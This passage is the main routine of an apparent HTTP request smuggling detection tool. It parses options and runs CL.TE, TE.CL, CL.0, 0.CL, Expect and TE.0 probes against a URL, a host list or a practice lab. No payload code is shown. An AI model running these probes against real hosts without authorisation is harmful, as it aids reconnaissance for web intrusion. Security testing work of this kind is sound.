    parser.add_argument("--chunk-ext", help="Test chunk extension variations (exotic chunk framing)", action="store_true")
    return parser.parse_args()

# ---------------
# ---- MAIN -----
# ---------------

if __name__ == "__main__":
    print_banner()
    args = parse_args()

    silent = args.silent
    method = args.method.upper()
    all_methods = args.all_methods
    user_agent = args.user_agent

    # Connection mode (globals used by prepare_socket, make_url, etc.)
    global scheme, target_port, use_tls, spam_count, chunk_ext, socket_timeout, custom_headers
    scheme = "http" if args.http else "https"
    use_tls = not args.http
    target_port = args.port if args.port else (80 if args.http else 443)
    spam_count = args.spam if args.spam else 1
    chunk_ext = args.chunk_ext
    socket_timeout = args.timeout
    custom_headers = args.header if args.header else []

    # Mutation set: extend lists if --exhaustive
    if args.exhaustive:
        TE_HEADERS_VARIATIONS.extend(TE_EXTRA)
        CL_HEADERS_VARIATIONS.extend(CL_EXTRA)
        print_and_save_to_file(f"{GREEN}[>]{RESET} Exhaustive mode: {len(TE_HEADERS_VARIATIONS)} TE mutations, {len(CL_HEADERS_VARIATIONS)} CL mutations")

    # --- Lab validation mode ---
    if args.testlab:
        if args.testlab == "list":
            print_lab_list()
            exit(0)
        if args.testlab not in LAB_TYPES:
            print_and_save_to_file(f"{RED}[!]{RESET} Unknown lab type: {args.testlab}")
            print_lab_list()
            exit(1)
        if not args.url:
            print_and_save_to_file(f"{RED}[!]{RESET} --testlab requires -u <lab-url>")
            exit(1)
        silent = False  # always verbose in lab mode
        host, endpoint = host_or_endpoint(args.url)
        lab = LAB_TYPES[args.testlab]
        if lab["needs_endpoint"] and not endpoint:
            print_and_save_to_file(f"{RED}[!]{RESET} Lab type '{args.testlab}' needs an endpoint in the URL (e.g. -u host.net/resources/images/blog.svg)")
            exit(1)
        print_and_save_to_file(f"\n{GREEN}[>]{RESET} Lab validation mode: {BLUE}{args.testlab}{RESET}")
        print_and_save_to_file(f"{GREEN}[>]{RESET} Target: {BLUE}{host}{RESET}")
        if endpoint:
            print_and_save_to_file(f"{GREEN}[>]{RESET} Endpoint: {BLUE}/{endpoint}{RESET}")
        try:
            if not health_check(host):
                print_and_save_to_file(f"{RED}[!]{RESET} Lab is not reachable — is it still running?")
                exit(1)
            results = run_lab(args.testlab, host, endpoint, user_agent)
            passed = print_lab_results(results, args.testlab)
            exit(0 if passed else 1)
        except KeyboardInterrupt:
            print_and_save_to_file(f"{GREEN}[+]{RESET} Exiting...")
            exit(1)
        except Exception as e:
            print_and_save_to_file(f"{GREEN}[+]{RESET} Error: ", e)
            exit(1)

    # --- Normal scan mode ---
    if not args.clte and not args.tecl and not args._0CL and not args.CL0 and not args.expect and not args.te0 and not args.all:
        print_and_save_to_file(f"{GREEN}[>]{RESET} Use --clte, --tecl, --CL0, --_0CL, --expect, or --te0 to target specific vectors, or use --all for a full scan.")
        print_and_save_to_file(f"{GREEN}[>]{RESET} Or use --testlab <type> for lab validation (--testlab list for options).")
        exit(1)
    if args.url:
        url = args.url
        host, endpoint = host_or_endpoint(url)
        print_and_save_to_file(f"\n{GREEN}[>]{RESET} Testing host: ", f"{BLUE}{host}{RESET}")
        print_and_save_to_file(f"{GREEN}[>]{RESET} Testing method: ", f"{BLUE}{method}{RESET}")
        print_and_save_to_file(f"{GREEN}[>]{RESET} Testing endpoint: {BLUE}/{endpoint}{RESET}")
        try:
            if not health_check(host):
                exit(1)
            trace(host, user_agent)
            if args.clte:
                run_with_methods(detect_clte, host, user_agent)
            if args.tecl:
                run_with_methods(detect_tecl, host, user_agent)
            if args.CL0:
                run_with_methods(detect_cl0, host, user_agent, endpoint)
            if args._0CL:
                run_with_methods(_0CL_detection, host, user_agent, endpoint)
            if args.expect:
                run_with_methods(detect_expect, host, user_agent, endpoint)
            if args.te0:
                run_with_methods(detect_te0, host, user_agent, endpoint)
            if args.all:
                run_with_methods(detect_clte, host, user_agent)
                run_with_methods(detect_tecl, host, user_agent)
                run_with_methods(detect_cl0, host, user_agent, endpoint)
                run_with_methods(_0CL_detection, host, user_agent, endpoint)
                run_with_methods(detect_expect, host, user_agent, endpoint)
                run_with_methods(detect_te0, host, user_agent, endpoint)
        except KeyboardInterrupt:
            print_and_save_to_file(f"{GREEN}[+]{RESET} Exiting...")
            exit(1)
        except Exception as e:
            print_and_save_to_file(f"{GREEN}[+]{RESET} Error: ", e)
            exit(1)
    if args.list:
        with open(args.list) as f:
            hosts = [h.strip() for h in f if h.strip()]
        TIMEOUT_SECS = 5 * 60  # 5 minutes
        for host in tqdm(hosts, desc="🔍 Scanning Hosts", unit="host"):
            try:
                with time_limit(TIMEOUT_SECS):
                    host, endpoint = host_or_endpoint(host)
                    print_and_save_to_file(f"\n{GREEN}[>]{RESET} Testing host: ", f"{BLUE}{host}{RESET}")
                    print_and_save_to_file(f"{GREEN}[>]{RESET} Testing method: ", f"{BLUE}{method}{RESET}")
                    print_and_save_to_file(f"{GREEN}[>]{RESET} Testing endpoint: {BLUE}/{endpoint}{RESET}")
                    if not health_check(host):
                        continue
                    trace(host, user_agent)
                    if args.clte:
                        run_with_methods(detect_clte, host, user_agent)
                    if args.tecl:
                        run_with_methods(detect_tecl, host, user_agent)
                    if args.CL0:
                        run_with_methods(detect_cl0, host, user_agent, endpoint)
                    if args._0CL:
                        run_with_methods(_0CL_detection, host, user_agent, endpoint)
                    if args.expect:
                        run_with_methods(detect_expect, host, user_agent, endpoint)
                    if args.te0:
                        run_with_methods(detect_te0, host, user_agent, endpoint)
                    if args.all:
                        run_with_methods(detect_clte, host, user_agent)
                        run_with_methods(detect_tecl, host, user_agent)
                        run_with_methods(detect_cl0, host, user_agent, endpoint)
                        run_with_methods(_0CL_detection, host, user_agent, endpoint)
                        run_with_methods(detect_expect, host, user_agent, endpoint)
                        run_with_methods(detect_te0, host, user_agent, endpoint)
            except TimeoutError:
                print_and_save_to_file(f"{GREEN}[+]{RESET} Timeout: {host}")
                continue
            except Exception as e:
                print_and_save_to_file(f"{GREEN}[+]{RESET} Error: ", e)
                continue
    if not args.url and not args.list:
        print_and_save_to_file(f"{GREEN}[>]{RESET} Please provide a host or a list of hosts to test")
        exit(1)
    print_and_save_to_file(f"\n{GREEN}[>]{RESET} Done\n")

